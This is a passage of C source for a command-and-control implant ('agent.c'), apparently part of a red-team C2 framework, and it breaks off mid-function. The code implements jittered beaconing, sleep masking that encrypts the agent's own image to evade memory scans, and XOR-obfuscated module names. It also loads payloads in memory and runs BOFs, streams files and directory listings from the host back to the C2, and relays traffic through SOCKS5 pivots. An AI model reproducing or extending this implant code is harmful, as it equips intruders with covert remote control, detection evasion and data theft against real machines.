/*
 * agent.c — reference hosted C agent.
 *
 * embedded config -> crypto backend -> selected transport -> session flow.
 * It checks in with the host profile sysinfo.c builds, brings up the message
 * tunnel, runs the in-memory file commands and module dispatch, and reconnects
 * with a fresh check-in when the C2 drops the tunnel while masking the idle
 * intervals between poll windows. Filesystem and identity commands are BOFs,
 * not beacon commands.
 *
 * The encrypted CBOR config, its per-build key and the build-wide magic string
 * are rendered at build time by the Go C2 (lib/cagent, via the Makefile's
 * CONFIG_SRC) and linked as data; embedded_config.h declares the symbols.
 */

#define _POSIX_C_SOURCE 200809L

#include "protocol.h"

#include "agent_args.h"
#include "agent_identity.h"
#include "resolver.h"
#include "stager_iface.h"

#ifndef C2_AGENT_ENABLE_BOF
#define C2_AGENT_ENABLE_BOF 1
#endif
#ifndef C2_AGENT_ENABLE_RVVM
#define C2_AGENT_ENABLE_RVVM 1
#endif

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
#include "bof.h"
#endif
#include "bof_host.h"
#include "fetch.h"
#include "fs_cmds.h"
#include "module_cache.h"
#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
#include "module.h"
#endif
#if C2_AGENT_ENABLE_RVVM
#include "rvvm.h"
#endif
#include "beacon_timing.h"
#include "embedded_config.h"
#include "gzip.h"
#include "memfile.h"
#include "obf.h"
#include "sysinfo.h"

#include "platform.h"

#if C2_PLATFORM_WINDOWS
/* The Windows CRT provider keeps its formatter beside it, so the path is
 * relative to this file rather than on the include path. */
#include "../platform/windows/crt_format.h"
#endif

#include "cbor.h"

#include <limits.h>
#include <stdarg.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#ifdef C2_AGENT_TRACE
#define TRACE(...)                                                             \
  do {                                                                         \
    fprintf(stderr, __VA_ARGS__);                                              \
    fflush(stderr);                                                            \
  } while (0)
#else
#define TRACE(...)                                                             \
  do {                                                                         \
  } while (0)
#endif

/* Weak defaults overridden by the generated config_embedded.c. An agent
 * built without a config links but cannot decrypt and exits at startup. A
 * PICO links one config object explicitly, so it has no weak fallbacks. */
#ifndef C2_AGENT_PICO
__attribute__((weak)) const uint8_t c2_embedded_config[] = {0};
__attribute__((weak)) const size_t c2_embedded_config_len = 0;
__attribute__((weak)) const uint8_t c2_magic_string[] = {0};
__attribute__((weak)) const size_t c2_magic_string_len = 0;
__attribute__((weak)) const uint8_t c2_config_key[] = {0};
__attribute__((weak)) const size_t c2_config_key_len = 0;
__attribute__((weak)) const char c2_build_version[] = "N/A";
#endif

/* ------------------------------------------------------------------------- */
/* Output buffer + builtin commands */
/* ------------------------------------------------------------------------- */

/* Command output is relayed in one tunnel frame. Keep it below the C2's
 * 8 MiB result cache and the 10 MiB frame cap; a larger builtin result must
 * not grow the agent heap without limit. */
#define AGENT_OUTPUT_MAX (8u << 20)
#define AGENT_OUTPUT_ALLOC (AGENT_OUTPUT_MAX + 1u)

typedef struct {
  char *p;
  size_t len;
  size_t cap;
} obuf;

static void obuf_append(obuf *b, const char *s, size_t n) {
  if (b == NULL || s == NULL || n == 0 || b->len >= AGENT_OUTPUT_MAX)
    return;
  if (n > AGENT_OUTPUT_MAX - b->len)
    n = AGENT_OUTPUT_MAX - b->len;
  size_t need = b->len + n + 1;
  if (need > b->cap) {
    size_t cap = b->cap ? b->cap : 256;
    while (cap < need) {
      if (cap > AGENT_OUTPUT_ALLOC / 2) {
        cap = AGENT_OUTPUT_ALLOC;
        break;
      }
      cap *= 2;
    }
    if (cap < need)
      return;
    char *np = (char *)realloc(b->p, cap);
    if (np == NULL)
      return;
    b->p = np;
    b->cap = cap;
  }
  memcpy(b->p + b->len, s, n);
  b->len += n;
  b->p[b->len] = '\0';
}

#define obuf_append_lit(b, s) obuf_append((b), (s), sizeof(s) - 1)

/* Append a bounded format result. snprintf returns the length it wanted, so
 * passing that value straight to obuf_append reads past the buffer when the
 * value did not fit; clamp it to what was written.
 *
 * The Windows build links its own CRT, where stdio's vsnprintf resolves to the
 * mingw __mingw_vsnprintf that nothing provides; use the agent's formatter
 * there so the keyed output helper keeps working without an ANSI stdio. */
static void obuf_printf(obuf *b, const char *fmt, ...)
    __attribute__((format(printf, 2, 3)));

static void obuf_printf(obuf *b, const char *fmt, ...) {
  char msg[320];
  va_list ap;
  va_start(ap, fmt);
#if C2_PLATFORM_WINDOWS
  int n = c2_crt_vsnprintf(msg, sizeof(msg), fmt, ap);
#else
  int n = vsnprintf(msg, sizeof(msg), fmt, ap);
#endif
  va_end(ap);
  if (n > 0)
    obuf_append(b, msg, (size_t)n < sizeof(msg) ? (size_t)n : sizeof(msg) - 1);
}

/*
 * Idle between C2 lifecycles. The stager owns the mask and publishes its entry
 * point beside the agent; the call runs on this thread after the image has been
 * made writable and XORed. If no mask stub was installed, a supervising parent
 * can reclaim the process instead.
 *
 * The active mask encrypts the agent image and heap (the Linux stager also
 * masks the live thread stacks), so no other thread may execute agent code
 * while it is applied. A SOCKS5 relay manager outlives the BOF that started
 * it, so the mask waits until the last manager is joined and no host call is
 * in flight; until then the agent sleeps like a plain process.
 */
static void agent_sleep(const c2_agent_config *cfg, unsigned secs) {
  /* Join finished workers and wait for the last one to leave the image before
   * an in-process or stager mask encrypts it. */
  if (c2_bof_work_quiesce() != 0 ||
      c2_platform_threads_wait_idle(C2_PLATFORM_WORKER_QUIESCE_MS) != 1) {
    c2_platform_sleep_ms(secs * 1000u);
    return;
  }
  /* The stager publishes the mask next to the agent. Use it whenever it is
   * present, even if an older embedded config forgot to set IsRunByStager;
   * a standalone agent has no valid GS block, so bind simply fails. */
  if (c2_stager_mask_available() && c2_stager_masked_sleep(secs) == 0)
    return;
  /* No in-place masker: a supervising parent reclaims the process instead. */
  if (cfg->is_run_by_stager && c2_agent_identity_supervisor_present())
    exit(0);
  c2_platform_sleep_ms(secs * 1000u);
}

static int agent_kill_date_reached(const c2_agent_config *cfg) {
  return c2_bt_kill_date_reached(cfg->kill_date, (int64_t)time(NULL));
}

/* Sleep without outliving the kill date. Returns 0 when the agent should exit
 * instead of sleeping again. */
static int agent_wait(const c2_agent_config *cfg, unsigned secs) {
  int64_t now = (int64_t)time(NULL);
  if (c2_bt_kill_date_reached(cfg->kill_date, now))
    return 0;
  unsigned capped = c2_bt_kill_date_cap(secs, cfg->kill_date, now);
  if (capped == 0)
    return !c2_bt_kill_date_reached(cfg->kill_date, now);
  agent_sleep(cfg, capped);
  return !agent_kill_date_reached(cfg);
}

/* The C agent masks the idle gap between poll windows. The default profile is
 * 30-60s of masked sleep, matching the shipped C agent config. */
#define C2_DEFAULT_POLL_WINDOW 5

static unsigned c2_poll_interval_seconds(const c2_agent_config *cfg) {
  int32_t v =
      cfg != NULL ? __atomic_load_n(&cfg->poll_interval, __ATOMIC_RELAXED) : 0;
  return c2_bt_interval(v);
}

static int32_t poll_jitter_percent(const c2_agent_config *cfg) {
  int32_t v = cfg != NULL ? __atomic_load_n(&cfg->jitter, __ATOMIC_RELAXED) : 0;
  return c2_bt_jitter(v);
}

static uint32_t poll_random_u32(const c2_crypto_backend *be) {
  uint32_t r = 0;
  if (be == NULL || be->random == NULL ||
      be->random(be->ctx, (uint8_t *)&r, sizeof r) != 0)
    r = (uint32_t)time(NULL);
  return r;
}

static unsigned c2_jittered_sleep(const c2_crypto_backend *be,
                                  const c2_agent_config *cfg,
                                  unsigned interval) {
  return c2_bt_jittered(interval, poll_jitter_percent(cfg),
                        poll_random_u32(be));
}

static unsigned c2_poll_sleep_seconds(const c2_crypto_backend *be,
                                      const c2_agent_config *cfg) {
  return c2_jittered_sleep(be, cfg, c2_poll_interval_seconds(cfg));
}

static unsigned c2_initial_delay_seconds(const c2_crypto_backend *be,
                                         const c2_agent_config *cfg) {
  return c2_bt_initial(c2_poll_interval_seconds(cfg), poll_jitter_percent(cfg),
                       poll_random_u32(be));
}

static unsigned c2_backoff_sleep_seconds(const c2_crypto_backend *be,
                                         const c2_agent_config *cfg,
                                         unsigned failures) {
  return c2_bt_backoff(c2_poll_interval_seconds(cfg), failures,
                       poll_jitter_percent(cfg), poll_random_u32(be));
}

static int cmd_eq(c2_str a, const char *b) {
  if (a.len == 0 || a.ptr == NULL)
    return 0;
  size_t bl = strlen(b);
  if (a.len != bl)
    return 0;
  return memcmp(a.ptr, b, bl) == 0;
}

/* The single C2 -> agent delivery path.
 *
 * `download <name>` caches a hosted file in memfs; `put --file <name> --path
 * <dest> --checksum <sha256>` is the same fetch with a destination and a digest
 * to verify. Module payloads and dependency images go through the same helper,
 * so every byte the C2 sends the agent arrives one way. */
static void run_download(c2_agent_session *s, c2_memfile *mem,
                         const c2_str_list *cmd, obuf *out) {
  char file[512] = "";
  c2_cmd_pick_flag(cmd, "--file", file, sizeof(file));
  if (file[0] == '\0')
    c2_cmd_argn(cmd, 1, file, sizeof(file));
  if (file[0] == '\0') {
    static const char msg[] = "download failed: missing file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  /* No destination means the memfs cache key of the hosted name, which is where
   * a payload the agent later loads is expected to live. */
  char dest[512] = "";
  c2_cmd_pick_flag(cmd, "--path", dest, sizeof(dest));
  if (dest[0] == '\0' &&
      c2_memfile_key(file, strlen(file), dest, sizeof(dest)) == 0) {
    static const char msg[] = "download failed: bad name\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }
  int memfs_dest = c2_memfile_is_path(dest);

  char checksum[128] = "";
  c2_cmd_pick_flag(cmd, "--checksum", checksum, sizeof(checksum));

  char got[C2_SHA256_BYTES * 2 + 1] = {0};
  char err[192] = {0};
  c2_status st = c2_deliver_file(s, mem, c2_str_of(file, strlen(file)), dest,
                                 checksum, got, sizeof(got), err, sizeof(err));
  if (st != C2_OK) {
    obuf_printf(out, "%s failed: %s: %s\n", memfs_dest ? "download" : "upload",
                dest, err[0] != '\0' ? err : c2_status_str(st));
    return;
  }

  if (memfs_dest) {
    obuf_append_lit(out, "downloaded\n");
    return;
  }
  obuf_printf(out, "%s uploaded, sha256sum: %s\n", dest, got);
}

#ifdef _WIN32
#define C2_GET_SEP '\\'
#else
#define C2_GET_SEP '/'
#endif

/* `get --file_path <path> --offset <n> --token <stream> [--filter <text>]`:
 * the operator download half of the transfer commands. A regular file is
 * streamed over the FTP route; a directory is walked and its regular files are
 * printed as newline-separated paths, which is the list the legacy operator
 * fetches one by one. */
typedef struct {
  obuf *out;
  const char *filter;
  const char *dir;
  unsigned depth;
  int first;
} get_walk;

static int get_walk_dir(get_walk *w, const char *dir, unsigned depth);

static int get_walk_cb(void *vctx, const char *name, const c2_fs_stat *st) {
  get_walk *w = (get_walk *)vctx;
  char full[C2_PATH_MAX];
  int n = snprintf(full, sizeof(full), "%s%c%s", w->dir, C2_GET_SEP, name);
  if (n < 0 || (size_t)n >= sizeof(full))
    return 0;
  if (st->is_dir) {
    if (w->depth < 64)
      get_walk_dir(w, full, w->depth + 1);
    return 0;
  }
  if (!st->is_regular)
    return 0;
  /* The Go agent compiles the filter as a regular expression; the C agent has
   * no regex engine, so a non-empty filter is matched as a literal substring
   * against the file name. */
  if (w->filter != NULL && w->filter[0] != '\0' &&
      strstr(name, w->filter) == NULL)
    return 0;
  if (!w->first)
    obuf_append_lit(w->out, "\n");
  obuf_append(w->out, full, strlen(full));
  w->first = 0;
  return 0;
}

static int get_walk_dir(get_walk *w, const char *dir, unsigned depth) {
  get_walk here = *w;
  here.dir = dir;
  here.depth = depth;
  c2_fs_list_dir(dir, get_walk_cb, &here);
  w->first = here.first;
  return 0;
}

/* Disk chunk source for the upload stream. */
static c2_status get_chunk(void *vctx, uint8_t *out, size_t cap, size_t *len) {
  FILE *f = (FILE *)vctx;
  size_t n = fread(out, 1, cap, f);
  if (n == 0 && ferror(f))
    return C2_ERR_IO;
  *len = n;
  return C2_OK;
}

static void run_get(c2_agent_session *s, const c2_str_list *cmd, obuf *out) {
  char path[C2_PATH_MAX] = "";
  c2_cmd_pick_flag(cmd, "--file_path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_pick_flag(cmd, "--path", path, sizeof(path));
  if (path[0] == '\0')
    c2_cmd_argn(cmd, 1, path, sizeof(path));
  if (path[0] == '\0') {
    static const char msg[] = "get failed: missing file path\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  c2_fs_stat st;
  if (c2_fs_stat_path(path, &st) != C2_OK) {
    obuf_printf(out, "get failed: cannot stat %s\n", path);
    return;
  }

  if (st.is_dir) {
    char filter[512] = "";
    c2_cmd_pick_flag(cmd, "--filter", filter, sizeof(filter));
    get_walk w = {out, filter, path, 0, 1};
    get_walk_dir(&w, path, 0);
    if (w.first) {
      static const char msg[] = "get: no files matched\n";
      obuf_append(out, msg, sizeof(msg) - 1);
    }
    return;
  }
  if (!st.is_regular) {
    static const char msg[] = "get failed: not a regular file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  char token[512] = "";
  c2_cmd_pick_flag(cmd, "--token", token, sizeof(token));
  if (token[0] == '\0') {
    static const char msg[] = "get failed: missing stream token\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  char offset_text[32] = "0";
  c2_cmd_pick_flag(cmd, "--offset", offset_text, sizeof(offset_text));
  char *end = NULL;
  unsigned long long offset = strtoull(offset_text, &end, 10);
  if (end == offset_text || (end != NULL && *end != '\0') || offset > st.size ||
      offset > (unsigned long long)LONG_MAX) {
    static const char msg[] = "get failed: invalid offset\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }

  FILE *f = fopen(path, "rb");
  if (f == NULL) {
    static const char msg[] = "get failed: cannot open source file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }
  if (offset > 0 && fseek(f, (long)offset, SEEK_SET) != 0) {
    fclose(f);
    static const char msg[] = "get failed: cannot seek source file\n";
    obuf_append(out, msg, sizeof(msg) - 1);
    return;
  }
  c2_status up = c2_session_upload_stream(s, c2_str_of(token, strlen(token)),
                                          get_chunk, f);
  fclose(f);
  if (up != C2_OK) {
    obuf_printf(out, "get failed: %s\n", c2_status_str(up));
    return;
  }
  obuf_printf(out, "Success: %s has been sent\n", path);
}

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
/* Memfs key of an in-memory dependency image: <prefix><module>.<ext>. */
static int dependency_key(const char *module, char *key, size_t cap) {
  char prefix[16];
  if (c2_memfile_prefix(prefix, sizeof(prefix)) == 0)
    return -1;
  int n =
      snprintf(key, cap, "%s%s.%s", prefix, module, c2_platform_module_ext());
  return (n < 0 || (size_t)n >= cap) ? -1 : n;
}

/* Compare an image against the C2-provided SHA-256. An empty checksum means the
 * caller has no identity to verify. */
static int dependency_matches(c2_agent_session *s, const uint8_t *data,
                              size_t len, const char *checksum) {
  if (checksum == NULL || checksum[0] == '\0')
    return 1;
  if (s->be->sha256 == NULL)
    return 0;
  uint8_t digest[C2_SHA256_BYTES];
  if (s->be->sha256(s->be->ctx, data, len, digest) != 0)
    return 0;
  char hex[C2_SHA256_BYTES * 2 + 1];
  c2_hex_encode(digest, sizeof(digest), hex);
  hex[C2_SHA256_BYTES * 2] = '\0';
  return c2_str_eq_ci(hex, checksum);
}

/*
 * Ensure an in-memory dependency module is resident in memfs. A cached image is
 * reused only when it matches the SHA-256 the C2 supplied for this run; a stale
 * copy is replaced with one fresh <module>.<arch>.gz download. The loader
 * dependency itself is platform-specific (coffloader_linux on Linux, the
 * COFFLoader DLL on Windows); the cached image and digest logic are shared.
 */
static c2_status ensure_dependency(c2_agent_session *s, c2_memfile *mem,
                                   const char *module, const char *checksum) {
  char key[128];
  int key_len = dependency_key(module, key, sizeof(key));
  if (key_len < 0)
    return C2_ERR_NOMEM;

  uint8_t *probe = NULL;
  size_t probe_len = 0;
  if (c2_memfile_read_alloc(mem, c2_str_of(key, (size_t)key_len), &probe,
                            &probe_len) == C2_OK) {
    int match = dependency_matches(s, probe, probe_len, checksum);
    free(probe);
    if (match)
      return C2_OK;
  }

  char name[96];
  int n =
      snprintf(name, sizeof(name), "%s.%s.gz", module, c2_platform_goarch());
  if (n < 0 || (size_t)n >= sizeof(name))
    return C2_ERR_NOMEM;

  /* The C2 hashes the payload image, not the archive it hosts, so the digest is
   * checked after unwrapping. */
  uint8_t *so = NULL;
  size_t so_len = 0;
  c2_status st = c2_fetch_payload(s, c2_str_of(name, (size_t)n), checksum, 1,
                                  8u * 1024u * 1024u, 16u * 1024u * 1024u, &so,
                                  &so_len, NULL, 0);
  if (st == C2_OK)
    st = c2_memfile_write(mem, c2_str_of(key, (size_t)key_len), so, so_len);
  free(so);
  return st;
}

/* Read a dependency image that ensure_dependency() put in memfs. */
static c2_status load_dependency(c2_memfile *mem, const char *module,
                                 uint8_t **img, size_t *len) {
  char key[128];
  int key_len = dependency_key(module, key, sizeof(key));
  if (key_len < 0)
    return C2_ERR_NOMEM;
  return c2_memfile_read_alloc(mem, c2_str_of(key, (size_t)key_len), img, len);
}
#endif

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
static c2_bof_host agent_bof_host(c2_bof_host_ctx *host_ctx) {
  return (c2_bof_host){
      .ctx = host_ctx,
      .read = c2_bof_host_read,
      .write = c2_bof_host_write,
      .upload = c2_bof_host_upload,
      .sha256 = c2_bof_host_sha256,
      .relay = c2_bof_host_relay,
      .list = c2_bof_host_list,
      .release = c2_bof_host_release,
  };
}
#endif

#if C2_AGENT_ENABLE_BOF
/* Run one BOF object already in memory through the platform's loader
 * dependency. `tokens` are the packed-arg tokens c2_bof_pack_args consumes. */
static void execute_bof(c2_agent_session *s, c2_memfile *mem,
                        const uint8_t *bof, size_t bof_len,
                        const char *export_name, const c2_str *tokens,
                        size_t tokenc, const char *dep_checksum, obuf *out) {
  char dependency[32];
  if (c2_platform_bof_dependency(dependency, sizeof(dependency)) == 0) {
    obuf_append_lit(out, "module: loader unavailable\n");
    return;
  }
  if (ensure_dependency(s, mem, dependency, dep_checksum) != C2_OK) {
    obuf_append_lit(out, "module: loader unavailable\n");
    return;
  }
  uint8_t *loader = NULL;
  size_t loader_len = 0;
  if (load_dependency(mem, dependency, &loader, &loader_len) != C2_OK) {
    obuf_append_lit(out, "module: loader unavailable\n");
    return;
  }

  size_t packed_cap = 4;
  for (size_t i = 0; i < tokenc; i++)
    packed_cap += 8 + tokens[i].len * 4;
  uint8_t *packed = (uint8_t *)malloc(packed_cap);
  size_t packed_len = 0;
  char *result = NULL;
  size_t result_len = 0;
  c2_status st = C2_OK;
  c2_bof_host_ctx host_ctx = {s, mem};
  c2_bof_host host = agent_bof_host(&host_ctx);
  if (packed == NULL) {
    st = C2_ERR_NOMEM;
  } else if (tokenc > 0) {
    st = c2_bof_pack_args(tokens, tokenc, packed, packed_cap, &packed_len);
  }
  if (st == C2_OK)
    st = c2_bof_run_len(loader, loader_len, bof, bof_len,
                        (export_name != NULL && export_name[0]) ? export_name
                                                                : "go",
                        packed, packed_len, &host, &result, &result_len);
  if (st == C2_OK && result != NULL) {
    obuf_append(out, result, result_len);
    free(result);
  } else if (result != NULL) {
    obuf_append_lit(out, "module: ");
    obuf_append(out, result, strnlen(result, result_len));
    obuf_append_lit(out, "\n");
    free(result);
  } else if (st != C2_OK) {
    obuf_printf(out, "module: run failed st=%d\n", (int)st);
  }
  free(packed);
  free(loader);
}

/* `bof <object> [export] [args...]`: run a relocatable BOF through the
 * platform loader dependency. Args are prefixed tokens (i/s/z/Z/b); when the
 * first optional token starts with such a prefix it is an argument and the
 * export defaults to "go". */

#endif /* C2_AGENT_ENABLE_BOF */

#if C2_AGENT_ENABLE_RVVM
/* "rvvm_linux", XORed with C2_OBF_KEY. */
static const uint8_t dep_rvvm_name[] = {0x28, 0x2c, 0x2c, 0x37, 0x05,
                                        0x36, 0x33, 0x34, 0x2f, 0x22};

/* Run one RV32 guest executable already in memory through the interpreter
 * dependency. `bof_args` is the packed COFF argument buffer. */
static void execute_rv(c2_agent_session *s, c2_memfile *mem,
                       const uint8_t *image, size_t image_len,
                       const uint8_t *bof_args, size_t bof_len,
                       const char *dep_checksum, obuf *out) {
  char interpreter[32];
  if (c2_obf_decode(dep_rvvm_name, sizeof(dep_rvvm_name), interpreter,
                    sizeof(interpreter)) == 0) {
    obuf_append_lit(out, "rv: interpreter unavailable\n");
    return;
  }
  if (ensure_dependency(s, mem, interpreter, dep_checksum) != C2_OK) {
    obuf_append_lit(out, "rv: interpreter unavailable\n");
    return;
  }
  uint8_t *loader = NULL;
  size_t loader_len = 0;
  if (load_dependency(mem, interpreter, &loader, &loader_len) != C2_OK) {
    obuf_append_lit(out, "rv: interpreter unavailable\n");
    return;
  }

  char *result = NULL;
  c2_bof_host_ctx host_ctx = {s, mem};
  c2_bof_host host = agent_bof_host(&host_ctx);
  c2_status st = c2_rv_run(loader, loader_len, image, image_len, bof_args,
                           bof_len, &host, &result);
  if (st == C2_OK && result != NULL) {
    obuf_append(out, result, strlen(result));
    free(result);
  } else if (result != NULL) {
    obuf_append_lit(out, "rv: ");
    obuf_append(out, result, strlen(result));
    obuf_append_lit(out, "\n");
    free(result);
  } else if (st != C2_OK) {
    obuf_append_lit(out, "rv: run failed\n");
  }
  free(loader);
}
#endif /* C2_AGENT_ENABLE_RVVM */

/* Set when the C2 must learn a changed poll profile from a check-in. */
static atomic_int *g_need_checkin;
/* Live config, so a C2 command can retune beaconing without reconnecting. */
static c2_agent_config *g_runtime_cfg;

/* Original profile saved by `!proxy_tune --mode on` and restored by
 * `--mode off` when the SOCKS5 pivot stops. */
static int g_pivot_tuned;
static int32_t g_saved_poll_interval;
static int32_t g_saved_poll_window;

/* Parse a decimal profile value and enforce the same bounds the Go agent
 * uses. Returns 0 on success, -1 on malformed or out-of-range input. */
static int parse_sleep_value(const char *text, long min, long max, long *out) {
  if (text == NULL || text[0] == '\0')
    return -1;
  char *end = NULL;
  long value = strtol(text, &end, 10);
  if (end == text || *end != '\0' || value < min || value > max)
    return -1;
  *out = value;
  return 0;
}

/* `!set_sleep --interval <seconds> [--jitter <percent>]`: retune the beacon
 * profile used by the check-in and sleep loops. Omitted fields keep their
 * current values. */
static void run_set_sleep(const c2_str_list *cmd, obuf *out) {
  if (g_runtime_cfg == NULL) {
    obuf_append_lit(out, "set_sleep: runtime config unavailable\n");
    return;
  }
  char interval_text[32] = "";
  char jitter_text[32] = "";
  c2_cmd_pick_flag(cmd, "--interval", interval_text, sizeof(interval_text));
  c2_cmd_pick_flag(cmd, "--jitter", jitter_text, sizeof(jitter_text));
  int changed = 0;
  long interval =
      __atomic_load_n(&g_runtime_cfg->poll_interval, __ATOMIC_RELAXED);
  long jitter = __atomic_load_n(&g_runtime_cfg->jitter, __ATOMIC_RELAXED);
  if (interval_text[0] != '\0') {
    if (parse_sleep_value(interval_text, 1, 86400, &interval) != 0) {
      obuf_append_lit(out, "set_sleep: interval must be 1-86400\n");
      return;
    }
    changed = 1;
  }
  if (jitter_text[0] != '\0') {
    if (parse_sleep_value(jitter_text, 0, 100, &jitter) != 0) {
      obuf_append_lit(out, "set_sleep: jitter must be 0-100\n");
      return;
    }
    changed = 1;
  }
  if (!changed) {
    obuf_append_lit(
        out, "usage: set_sleep --interval <1-86400> [--jitter <0-100>]\n");
    return;
  }
  __atomic_store_n(&g_runtime_cfg->poll_interval, (int32_t)interval,
                   __ATOMIC_RELAXED);
  __atomic_store_n(&g_runtime_cfg->jitter, (int32_t)jitter, __ATOMIC_RELAXED);
  if (g_need_checkin != NULL)
    atomic_store_explicit(g_need_checkin, 1, memory_order_release);
  obuf_printf(out, "profile updated: interval=%lds jitter=%ld%%\n", interval,
              jitter);
}

/* `!proxy_tune --mode on --interval <s> --window <s>` temporarily retunes the
 * poll profile while a SOCKS5 pivot is bound; `--mode off` restores the
 * pre-pivot interval and window. */
static void run_proxy_tune(const c2_str_list *cmd, obuf *out) {
  if (g_runtime_cfg == NULL) {
    obuf_append_lit(out, "proxy_tune: runtime config unavailable\n");
    return;
  }
  char mode[16] = "";
  c2_cmd_pick_flag(cmd, "--mode", mode, sizeof(mode));
  if (strcmp(mode, "on") == 0) {
    char interval_text[32] = "";
    char window_text[32] = "";
    c2_cmd_pick_flag(cmd, "--interval", interval_text, sizeof(interval_text));
    c2_cmd_pick_flag(cmd, "--window", window_text, sizeof(window_text));
    long interval = 0, window = 0;
    if (parse_sleep_value(interval_text, 1, 86400, &interval) != 0 ||
        parse_sleep_value(window_text, 1, 3600, &window) != 0) {
      obuf_append_lit(out, "usage: proxy_tune --mode on --interval <1-86400> "
                           "--window <1-3600>\n");
      return;
    }
    if (!g_pivot_tuned) {
      g_saved_poll_interval =
          __atomic_load_n(&g_runtime_cfg->poll_interval, __ATOMIC_RELAXED);
      g_saved_poll_window =
          __atomic_load_n(&g_runtime_cfg->poll_window, __ATOMIC_RELAXED);
      g_pivot_tuned = 1;
    }
    __atomic_store_n(&g_runtime_cfg->poll_interval, (int32_t)interval,
                     __ATOMIC_RELAXED);
    __atomic_store_n(&g_runtime_cfg->poll_window, (int32_t)window,
                     __ATOMIC_RELAXED);
    if (g_need_checkin != NULL)
      atomic_store_explicit(g_need_checkin, 1, memory_order_release);
    obuf_printf(out, "pivot profile active: interval=%lds window=%lds\n",
                interval, window);
    return;
  }
  if (strcmp(mode, "off") == 0) {
    if (!g_pivot_tuned) {
      obuf_append_lit(out, "proxy_tune: pivot profile not active\n");
      return;
    }
    __atomic_store_n(&g_runtime_cfg->poll_interval, g_saved_poll_interval,
                     __ATOMIC_RELAXED);
    __atomic_store_n(&g_runtime_cfg->poll_window, g_saved_poll_window,
                     __ATOMIC_RELAXED);
    g_pivot_tuned = 0;
    if (g_need_checkin != NULL)
      atomic_store_explicit(g_need_checkin, 1, memory_order_release);
    obuf_append_lit(out, "pivot profile restored\n");
    return;
  }
  obuf_append_lit(out, "usage: proxy_tune --mode on|off\n");
}

/* `!dns_query --token <t> --query <base64> [--server host[:port]]`: resolve
 * one raw DNS query for the C2 SOCKS5/DNS helper. A --server address is tried
 * first over UDP so internal records and TTLs survive; otherwise (or on
 * forwarding failure) the pluggable resolver handles A/AAAA locally. */
static void run_dns_query(const c2_str_list *cmd, obuf *out) {
  char token[128] = "";
  char query_b64[8192] = "";
  char server[256] = "";
  c2_cmd_pick_flag(cmd, "--token", token, sizeof(token));
  c2_cmd_pick_flag(cmd, "--query", query_b64, sizeof(query_b64));
  c2_cmd_pick_flag(cmd, "--server", server, sizeof(server));
  if (token[0] == '\0' || query_b64[0] == '\0') {
    obuf_append_lit(out, "dns_query: --token and --query are required\n");
    return;
  }
  uint8_t raw[4096];
  size_t raw_len = 0;
  if (c2_base64url_decode(query_b64, strlen(query_b64), raw, sizeof(raw),
                          &raw_len) != C2_OK ||
      raw_len <= 12 || raw_len > sizeof(raw)) {
    obuf_append_lit(out, "dns_query: invalid base64 query\n");
    return;
  }

  uint8_t *reply = (uint8_t *)malloc(65536u);
  if (reply == NULL) {
    obuf_append_lit(out, "dns_query: out of memory\n");
    return;
  }
  size_t reply_len = 0;
  int ok = 0;
  if (server[0] != '\0' &&
      c2_resolver_forward_udp(raw, raw_len, server, reply, 65536u, &reply_len,
                              10000) == 0) {
    ok = 1;
  } else {
    c2_resolver_config cfg;
    memset(&cfg, 0, sizeof(cfg));
    if (g_runtime_cfg != NULL) {
      cfg.doh_server = &g_runtime_cfg->doh_server;
      cfg.ca_pem = &g_runtime_cfg->ca_pem;
    }
    if (c2_resolver_query(&cfg, raw, raw_len, reply, 65536u, &reply_len) == 0)
      ok = 1;
  }
  if (ok && reply_len > 0)
    obuf_append(out, (const char *)reply, reply_len);
  else
    obuf_append_lit(out, "dns_query: resolution failed\n");
  free(reply);
}

#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
/* `!proxy_start --token <t> --target <host:port>`: the C2's SOCKS5 listener
 * asks this agent to serve one pivot connection. A Go agent has the relay
 * built in; this agent runs the socks5 BOF the C2 hosted when the operator ran
 * socks_start. Fetch it once (memfs cache), then run it with the token and the
 * target: the BOF dials the target, opens the proxy stream and relays. */
static void run_proxy_start(c2_agent_session *s, c2_memfile *mem,
                            const c2_str_list *cmd, obuf *out) {
  char token[128] = "";
  char target[256] = "";
  c2_cmd_pick_flag(cmd, "--token", token, sizeof(token));
  c2_cmd_pick_flag(cmd, "--target", target, sizeof(target));
  if (token[0] == '\0' || target[0] == '\0') {
    obuf_append_lit(out, "proxy_start: --token and --target are required\n");
    return;
  }

  /* "socks5", XORed with C2_OBF_KEY. */
  static const uint8_t dep_socks5_name[] = {0x29, 0x35, 0x39, 0x31, 0x29, 0x6f};
  char relay[16];
  if (c2_obf_decode(dep_socks5_name, sizeof(dep_socks5_name), relay,
                    sizeof(relay)) == 0) {
    obuf_append_lit(out, "proxy_start: relay unavailable\n");
    return;
  }
  uint8_t *bof = NULL;
  size_t bof_len = 0;
  /* The hosted archive carries no per-connection checksum; the session that
   * fetches it is already authenticated and encrypted. */
  if (ensure_dependency(s, mem, relay, NULL) != C2_OK ||
      load_dependency(mem, relay, &bof, &bof_len) != C2_OK) {
    obuf_append_lit(out, "proxy_start: relay unavailable\n");
    return;
  }

  char token_arg[160];
  char target_arg[300];
  int n = snprintf(token_arg, sizeof(token_arg), "z%s", token);
  int m = snprintf(target_arg, sizeof(target_arg), "z%s", target);
  if (n <= 0 || (size_t)n >= sizeof(token_arg) || m <= 0 ||
      (size_t)m >= sizeof(target_arg)) {
    free(bof);
    obuf_append_lit(out, "proxy_start: argument too long\n");
    return;
  }
  c2_str args[2];
  args[0] = c2_str_of(token_arg, (size_t)n);
  args[1] = c2_str_of(target_arg, (size_t)m);

